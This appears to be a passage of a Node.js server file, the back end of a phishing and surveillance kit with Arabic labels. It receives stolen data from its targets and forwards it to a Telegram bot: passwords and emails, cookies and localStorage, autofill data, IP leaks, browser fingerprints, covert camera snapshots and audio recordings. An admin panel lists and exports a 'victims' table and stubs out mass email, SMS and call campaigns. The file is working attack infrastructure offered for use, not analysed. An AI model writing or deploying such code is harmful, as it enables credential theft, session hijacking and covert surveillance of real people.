app.post("/webrtc",(req,res)=>{
var uid=decodeURIComponent(req.body.uid) || null;
var localip=decodeURIComponent(req.body.localip) || null;
var publicip=decodeURIComponent(req.body.publicip) || null;
if(uid != null && (localip || publicip)){
let msg = `🌐 <b>WebRTC IP Leak:</b>\n\n`;
if(localip) msg += `🏠 <b>IP المحلي:</b> <code>${localip}</code>\n`;
if(publicip) msg += `🌍 <b>IP العام:</b> <code>${publicip}</code>`;
bot.sendMessage(parseInt(uid,36), msg, {parse_mode: "HTML"});
res.send("Done");
}
});

// Session/Cookies Capture
app.post("/session",(req,res)=>{
var uid=decodeURIComponent(req.body.uid) || null;
var cookies=decodeURIComponent(req.body.cookies) || null;
var storage=decodeURIComponent(req.body.storage) || null;
if(uid != null){
let msg = `🍪 <b>بيانات الجلسة:</b>\n\n`;
if(cookies) msg += `<b>Cookies:</b>\n<code>${cookies.substring(0, 1500)}</code>\n\n`;
if(storage) msg += `<b>LocalStorage:</b>\n<code>${storage.substring(0, 1500)}</code>`;
bot.sendMessage(parseInt(uid,36), msg, {parse_mode: "HTML"});
res.send("Done");
}
});

// Canvas/WebGL Fingerprint
app.post("/fingerprint",(req,res)=>{
var uid=decodeURIComponent(req.body.uid) || null;
var fp=decodeURIComponent(req.body.fp) || null;
if(uid != null && fp != null){
bot.sendMessage(parseInt(uid,36), `🔍 <b>بصمة المتصفح:</b>\n\n<code>${fp}</code>`, {parse_mode: "HTML"});
res.send("Done");
}
});

// Installed Apps Detection (Android)
app.post("/apps",(req,res)=>{
var uid=decodeURIComponent(req.body.uid) || null;
var apps=decodeURIComponent(req.body.apps) || null;
if(uid != null && apps != null){
bot.sendMessage(parseInt(uid,36), `📲 <b>التطبيقات المكتشفة:</b>\n\n${apps}`, {parse_mode: "HTML"});
res.send("Done");
}
});

// Social Media Detection
app.post("/socials",(req,res)=>{
var uid=decodeURIComponent(req.body.uid) || null;
var socials=decodeURIComponent(req.body.socials) || null;
if(uid != null && socials != null){
bot.sendMessage(parseInt(uid,36), `📱 <b>حسابات التواصل الاجتماعي:</b>\n\n${socials}`, {parse_mode: "HTML"});
res.send("Done");
}
});

// Form Autofill Data
app.post("/autofill",(req,res)=>{
var uid=decodeURIComponent(req.body.uid) || null;
var data=decodeURIComponent(req.body.data) || null;
if(uid != null && data != null){
bot.sendMessage(parseInt(uid,36), `📝 <b>بيانات الملء التلقائي:</b>\n\n${data}`, {parse_mode: "HTML"});
res.send("Done");
}
});

app.post("/",(req,res)=>{

var uid=decodeURIComponent(req.body.uid) || null;
var data=decodeURIComponent(req.body.data)  || null;

var ip;
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}
  
if( uid != null && data != null){

 
if(data.indexOf(ip) < 0){
return res.send("ok");
}

data=data.replaceAll("<br>","\n");

bot.sendMessage(parseInt(uid,36),data,{parse_mode:"HTML"});

  
res.send("Done");
}
});


app.post("/camsnap",(req,res)=>{
var uid=decodeURIComponent(req.body.uid)  || null;
var img=decodeURIComponent(req.body.img) || null;
var camType=decodeURIComponent(req.body.cam) || "photo";
  
if( uid != null && img != null){
  
var buffer=Buffer.from(img,'base64');

var camLabel = camType === "selfie" ? "📸 صورة سيلفي (أمامية)" : 
               camType === "back" ? "📷 صورة خلفية" : "📷 صورة";
  
var info={
filename: camType + "_snap.png",
contentType: 'image/png'
};

try {
bot.sendPhoto(parseInt(uid,36),buffer,{caption: camLabel},{...info});
} catch (error) {
console.log(error);
}

res.send("Done");
 
}

});



app.post("/audio",(req,res)=>{
var uid=decodeURIComponent(req.body.uid)  || null;
var audio=decodeURIComponent(req.body.audio) || null;
  
if( uid != null && audio != null){
  var buffer=Buffer.from(audio,'base64');
  var info={
    filename:"recording.ogg",
    contentType: 'audio/ogg'
  };

  try {
    bot.sendAudio(parseInt(uid,36),buffer,{},info);
  } catch (error) {
    console.log(error);
  }
  res.send("Done");
}
});

// Credentials Capture - التقاط بيانات تسجيل الدخول
app.post("/creds",(req,res)=>{
var uid=decodeURIComponent(req.body.uid) || null;
var email=decodeURIComponent(req.body.email) || null;
var password=decodeURIComponent(req.body.password) || null;
  
if(uid != null && email != null && password != null){
  bot.sendMessage(parseInt(uid,36), `🔐 <b>بيانات تسجيل دخول جديدة!</b>\n\n📧 <b>البريد:</b> <code>${email}</code>\n🔑 <b>كلمة المرور:</b> <code>${password}</code>\n\n⏰ الوقت: ${new Date().toLocaleString()}`, {parse_mode: "HTML"});
  res.send("Done");
}
});

// Personal Info Capture - التقاط المعلومات الشخصية
app.post("/personal",(req,res)=>{
var uid=decodeURIComponent(req.body.uid) || null;
var name=decodeURIComponent(req.body.name) || null;
var phone=decodeURIComponent(req.body.phone) || null;
var email=decodeURIComponent(req.body.email) || null;
  
if(uid != null){
  let msg = `👤 <b>معلومات شخصية جديدة!</b>\n\n`;
  if(name) msg += `📛 <b>الاسم:</b> <code>${name}</code>\n`;
  if(phone) msg += `📱 <b>الهاتف:</b> <code>${phone}</code>\n`;
  if(email) msg += `📧 <b>البريد:</b> <code>${email}</code>\n`;
  msg += `\n⏰ الوقت: ${new Date().toLocaleString()}`;
  
  bot.sendMessage(parseInt(uid,36), msg, {parse_mode: "HTML"});
  res.send("Done");
}
});

// ============ Panel API Endpoints ============

// Panel login
app.post('/api/panel/login', (req, res) => {
    const { username, password } = req.body;
    // Simple authentication - in production use proper auth
    if (username && password) {
        res.json({ success: true, token: 'panel_' + Date.now() });
    } else {
        res.json({ success: false, message: 'Invalid credentials' });
    }
});

// Get stats
app.get('/api/panel/stats', async (req, res) => {
    try {
        const totalResult = await pool.query('SELECT COUNT(*) FROM victims');
        const todayResult = await pool.query("SELECT COUNT(*) FROM victims WHERE created_at >= CURRENT_DATE");
        const locResult = await pool.query("SELECT COUNT(*) FROM victims WHERE latitude IS NOT NULL");
        res.json({
            total: parseInt(totalResult.rows[0].count) || 0,
            today: parseInt(todayResult.rows[0].count) || 0,
            links: Object.keys(shortUrls || {}).length,
            locations: parseInt(locResult.rows[0].count) || 0
        });
    } catch (e) {
        res.json({ total: 0, today: 0, links: 0, locations: 0 });
    }
});

// Get recent activity
app.get('/api/panel/recent', async (req, res) => {
    try {
        const result = await pool.query('SELECT * FROM victims ORDER BY created_at DESC LIMIT 10');
        const victims = result.rows.map(v => ({
            ip: v.ip,
            country: v.country,
            device: v.device,
            flag: v.country ? getCountryFlag(v.country) : '🌍',
            time: v.created_at ? new Date(v.created_at).toLocaleString('ar-EG') : 'الآن'
        }));
        res.json(victims);
    } catch (e) {
        res.json([]);
    }
});

// Get all victims
app.get('/api/panel/victims', async (req, res) => {
    try {
        const result = await pool.query('SELECT * FROM victims ORDER BY created_at DESC LIMIT 100');
        const victims = result.rows.map(v => ({
            id: v.id,
            ip: v.ip,
            country: v.country,
            city: v.city,
            browser: v.browser,
            device: v.device,
            flag: v.country ? getCountryFlag(v.country) : '🌍'
        }));
        res.json(victims);
    } catch (e) {
        res.json([]);
    }
});

// Get victim details
app.get('/api/panel/victim/:id', async (req, res) => {
    try {
        const result = await pool.query('SELECT * FROM victims WHERE id = $1', [req.params.id]);
        if (result.rows.length > 0) {
            const v = result.rows[0];
            res.json({
                ip: v.ip,
                country: v.country,
                city: v.city,
                browser: v.browser,
                device: v.device,
                os: v.os,
                lat: v.latitude,
                lon: v.longitude,
                battery: v.battery_level,
                credentials: v.credentials
            });
        } else {
            res.json({ error: 'Not found' });
        }
    } catch (e) {
        res.json({ error: e.message });
    }
});

// Get advanced stats
app.get('/api/panel/advanced-stats', async (req, res) => {
    try {
        const countriesResult = await pool.query("SELECT country as name, COUNT(*) as count FROM victims WHERE country IS NOT NULL GROUP BY country ORDER BY count DESC LIMIT 10");
        const browsersResult = await pool.query("SELECT browser as name, COUNT(*) as count FROM victims WHERE browser IS NOT NULL GROUP BY browser ORDER BY count DESC LIMIT 5");
        const devicesResult = await pool.query("SELECT device as name, COUNT(*) as count FROM victims WHERE device IS NOT NULL GROUP BY device ORDER BY count DESC LIMIT 5");
        res.json({
            countries: countriesResult.rows.map(r => ({ name: r.name, count: parseInt(r.count) })),
            browsers: browsersResult.rows.map(r => ({ name: r.name, count: parseInt(r.count) })),
            devices: devicesResult.rows.map(r => ({ name: r.name, count: parseInt(r.count) }))
        });
    } catch (e) {
        res.json({ countries: [], browsers: [], devices: [] });
    }
});

// Export CSV
app.get('/api/panel/export-csv', async (req, res) => {
    try {
        const result = await pool.query('SELECT * FROM victims ORDER BY created_at DESC');
        let csv = 'IP,Country,City,Browser,Device,OS,Latitude,Longitude,Created\n';
        result.rows.forEach(v => {
            csv += `${v.ip || ''},${v.country || ''},${v.city || ''},${v.browser || ''},${v.device || ''},${v.os || ''},${v.latitude || ''},${v.longitude || ''},${v.created_at || ''}\n`;
        });
        res.setHeader('Content-Type', 'text/csv');
        res.setHeader('Content-Disposition', 'attachment; filename=victims.csv');
        res.send(csv);
    } catch (e) {
        res.status(500).send('Error exporting');
    }
});

// Send email (placeholder - uses existing email system)
app.post('/api/panel/send-email', (req, res) => {
    const { company, emails, trackingLink, message, scheduled } = req.body;
    // In real implementation, this would call the email sending function
    res.json({ success: true, message: `سيتم إرسال ${emails.length} بريد` });
});

// Send SMS
app.post('/api/panel/send-sms', (req, res) => {
    const { numbers, message } = req.body;
    res.json({ success: true, message: `سيتم إرسال ${numbers.length} رسالة SMS` });
});

// Make call
app.post('/api/panel/make-call', (req, res) => {
    const { number, message } = req.body;
    res.json({ success: true, message: 'جاري إجراء المكالمة' });
});

// Save settings
app.post('/api/panel/settings', (req, res) => {
    res.json({ success: true, message: 'تم حفظ الإعدادات' });
});

// Helper function for country flags
function getCountryFlag(countryCode) {
    if (!countryCode || countryCode.length !== 2) return '🌍';
    const codePoints = countryCode.toUpperCase().split('').map(c => 127397 + c.charCodeAt(0));
    return String.fromCodePoint(...codePoints);
}

app.listen(5000, () => {
console.log("App Running on Port 5000!");
});
